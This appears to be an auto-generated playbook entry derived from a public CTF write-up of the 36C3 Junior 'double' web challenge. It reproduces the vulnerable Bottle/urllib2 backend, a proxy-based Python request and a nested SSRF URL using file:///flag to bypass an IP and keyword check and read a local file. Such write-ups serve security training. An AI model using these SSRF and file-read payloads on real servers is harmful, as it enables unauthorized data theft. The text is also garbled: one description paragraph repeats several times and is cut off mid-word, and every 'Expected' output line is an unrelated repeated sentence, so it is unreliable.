# double

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8AF6E00F3994A0DE`
> Repository: Dvd848/CTFs
> Original path: 2019_36C3_Junior/double.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2019_36C3_Junior/double.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2019 36 C 3 Junior
**Difficulty:** 

## Description

When accessing the site we get the following output: It looks like the root directory prints the source of the backend script. Using the /isup page, we can read a webpage via urllib2.urlopen(name).read(), assuming we comply with the preconditions: If our IP is identified as a remote IP (i.e. it starts with 127 or 172), we can only read URLs which contain both http and kuchenblech (note: The CTF domain was http://kuchenblech.xyz/). Local IPs can read any URL. 127.*.*.* should be familiar to everyone. Let's research 172.*.*.* addresses: If the 1st octet is 172 and the 2nd octet of a IPv4 address is 16–31, you have a private IP address, similar to 192.168.x.x or 10.x.x.x. These are the 3 privat

## Concept

When accessing the site we get the following output: It looks like the root directory prints the source of the backend script. Using the /isup page, we can read a webpage via urllib2.urlopen(name).read(), assuming we comply with the preconditions: If our IP is identified as a remote IP (i.e. it starts with 127 or 172), we can only read URLs which contain both http and kuchenblech (note: The CTF domain was http://kuchenblech.xyz/). Local IPs can read any URL. 127.*.*.* should be familiar to everyone. Let's research 172.*.*.* addresses: If the 1st octet is 172 and the 2nd octet of a IPv4 address is 16–31, you have a private IP address, similar to 192.168.x.x or 10.x.x.x. These are the 3 privat

## Objective

Reproduce the documented solution for double and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

python, file

## Phases

### exploitation: Solution

When accessing the site we get the following output: It looks like the root directory prints the source of the backend script. Using the /isup page, we can read a webpage via urllib2.urlopen(name).read(), assuming we comply with the preconditions: If our IP is identified as a remote IP (i.e. it starts with 127 or 172), we can only read URLs which contain both http and kuchenblech (note: The CTF domain was http://kuchenblech.xyz/). Local IPs can read any URL. 127.*.*.* should be familiar to every

```python
import string
import urllib2
from bottle import route, run, post, get, request

@get('/')
def index():
    with open(__file__) as f:
        return '' + "".join({'':'>'}.get(c,c) for c in f.read()) + ''

@post('/isup')
@get('/isup')
def isup():
    try:
        name = request.params.get('name', None)
        ip = request.environ.get('REMOTE_ADDR')
        is_remote = not (ip.startswith('127') or ip.startswith('172'))

        is_valid = all(x in name for x in ['http', 'kuchenblech'])
        if is_remote and not is_valid:
            raise Exception
        result = urllib2.urlopen(name).read()
        return result
    except:
        return 'Error'

run(host='0.0.0.0', server="paste", port=8080, reloader=False)
```

**Expected:** output: It looks like the root directory prints the source of the backend script.

### exploitation: Solution (command 2)

When accessing the site we get the following output: It looks like the root directory prints the source of the backend script. Using the /isup page, we can read a webpage via urllib2.urlopen(name).read(), assuming we comply with the preconditions: If our IP is identified as a remote IP (i.e. it starts with 127 or 172), we can only read URLs which contain both http and kuchenblech (note: The CTF domain was http://kuchenblech.xyz/). Local IPs can read any URL. 127.*.*.* should be familiar to every

```python
import requests

s = requests.Session()
def get_page(ip):
    r = s.get('http://{target_ip}/isup?name=file:///flag', proxies={'http': ip})
    return r.text

print get_page("http://{target_ip}:3131")
```

**Expected:** output: It looks like the root directory prints the source of the backend script.

### exploitation: Solution (command 3)

When accessing the site we get the following output: It looks like the root directory prints the source of the backend script. Using the /isup page, we can read a webpage via urllib2.urlopen(name).read(), assuming we comply with the preconditions: If our IP is identified as a remote IP (i.e. it starts with 127 or 172), we can only read URLs which contain both http and kuchenblech (note: The CTF domain was http://kuchenblech.xyz/). Local IPs can read any URL. 127.*.*.* should be familiar to every

Documented artifact:
http://{target_ip}/isup?name=http://{target_ip}/isup?kuchenblech=1%26name=file:///flag

**Expected:** output: It looks like the root directory prints the source of the backend script.

## Source

- Repository: `Dvd848/CTFs`
- Path: `2019_36C3_Junior/double.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2019_36C3_Junior/double.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
